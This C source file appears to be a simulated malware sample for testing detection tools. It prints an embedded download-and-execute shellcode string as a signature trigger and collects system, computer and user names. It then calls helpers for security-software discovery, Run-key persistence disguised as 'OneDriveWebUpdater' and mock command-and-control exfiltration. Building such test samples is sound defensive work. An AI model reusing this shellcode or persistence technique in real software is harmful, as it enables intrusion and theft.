// SAMPLE: g5_04 | SysInfoRecon | Group: Recon & In-Memory Scraping
// Technique: System Architecture & Processor Recon via GetNativeSystemInfo
// Compile: x86_64-w64-mingw32-gcc -O2 -o g5_04_sysinfo_recon.exe g5_04_sysinfo_recon.c

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include "../shared/effect_net.h"
#include "../shared/effect_secsoft.h"

static const char *arch_name(WORD arch) {
    switch (arch) {
        case PROCESSOR_ARCHITECTURE_AMD64:   return "x64";
        case PROCESSOR_ARCHITECTURE_INTEL:   return "x86";
        case PROCESSOR_ARCHITECTURE_ARM:     return "ARM";
        case PROCESSOR_ARCHITECTURE_ARM64:   return "ARM64";
        case PROCESSOR_ARCHITECTURE_IA64:    return "IA64";
        default:                             return "Unknown";
    }
}

int main(void) {
    /* detector-baseline marker g5_04_sysinfo_recon: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x54\x8b\x75\x3c\x8b\x74\x35\x78\x03\xf5\x56\x8b\x76\x20\x03\xf5\x33\xc9\x49\x41\xad\x33\xdb\x36\x0f\xbe\x14\x28\x38\xf2\x74\x08\xc1\xcb\x0d\x03\xda\x40\xeb\xef\x3b\xdf\x75\xe7\x5e\x8b\x5e\x24\x03\xdd\x66\x8b\x0c\x4b\x8b\x5e\x1c\x03\xdd\x8b\x04\x8b\x03\xc5\xc3\x75\x72\x6c\x6d\x6f\x6e\x2e\x64\x6c\x6c\x00\x43\x3a\x5c\x55\x2e\x65\x78\x65\x00\x33\xc0\x64\x03\x40\x30\x78\x0c\x8b\x40\x0c\x8b\x70\x1c\xad\x8b\x40\x08\xeb\x09\x8b\x40\x34\x8d\x40\x7c\x8b\x40\x3c\x95\xbf\x8e\x4e\x0e\xec\xe8\x84\xff\xff\xff\x83\xec\x04\x83\x2c\x24\x3c\xff\xd0\x95\x50\xbf\x36\x1a\x2f\x70\xe8\x6f\xff\xff\xff\x8b\x54\x24\xfc\x8d\x52\xba\x33\xdb\x53\x53\x52\xeb\x24\x53\xff\xd0\x5d\xbf\x98\xfe\x8a\x0e\xe8\x53\xff\xff\xff\x83\xec\x04\x83\x2c\x24\x62\xff\xd0\xbf\x7e\xd8\xe2\x73\xe8\x40\xff\xff\xff\x52\xff\xd0\xe8\xd7\xff\xff\xff");

    // --- GetNativeSystemInfo ---
    SYSTEM_INFO si;
    memset(&si, 0, sizeof(si));
    GetNativeSystemInfo(&si);

    fprintf(stderr, "[g5_04] Arch: %s | Processors: %lu | PageSize: %lu\n",
            arch_name(si.wProcessorArchitecture),
            (unsigned long)si.dwNumberOfProcessors,
            (unsigned long)si.dwPageSize);

    // Verification gate
    if (si.dwNumberOfProcessors == 0) {
        fprintf(stderr, "[g5_04] dwNumberOfProcessors is 0 — aborting proof write\n");
        return EXIT_FAILURE;
    }

    // --- Recon flavor: ComputerName & UserName ---
    char compName[MAX_COMPUTERNAME_LENGTH + 1] = {0};
    DWORD compLen = sizeof(compName);
    if (!GetComputerNameA(compName, &compLen)) {
        fprintf(stderr, "[g5_04] GetComputerNameA failed: %lu\n", GetLastError());
        // Non-fatal — just for recon flavor
        strncpy(compName, "unknown", sizeof(compName) - 1);
    }

    char userName[256] = {0};
    DWORD userLen = sizeof(userName);
    if (!GetUserNameA(userName, &userLen)) {
        fprintf(stderr, "[g5_04] GetUserNameA failed: %lu\n", GetLastError());
        strncpy(userName, "unknown", sizeof(userName) - 1);
    }

    fprintf(stderr, "[g5_04] ComputerName: %s | UserName: %s\n", compName, userName);

    // Build technique string encoding key facts
    char technique[128];
    snprintf(technique, sizeof(technique), "SysInfoRecon_%sCPU%lu",
             arch_name(si.wProcessorArchitecture),
             (unsigned long)si.dwNumberOfProcessors);

    int rc = write_c1_proof("g5_04_sysinfo_recon", technique);
    if (rc != 0) {
        fprintf(stderr, "[g5_04] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    fprintf(stderr, "[g5_04] Proof written — %s\n", technique);

    // ── Effect layer: secsoft discovery + Run-key persistence + mock-C2 exfil ──
    {
        EFFECT_APIS eff;
        effect_default_apis(&eff);
        char self_path[MAX_PATH];
        effect_self_path(&eff, self_path, sizeof(self_path));
        int nhits = effect_scan_secsoft(&eff, "g5_04_sysinfo_recon",
                                        "OneDriveWebUpdater", self_path);
        (void)nhits;
        effect_flush_receipt(&eff);
    }

    return EXIT_SUCCESS;
}
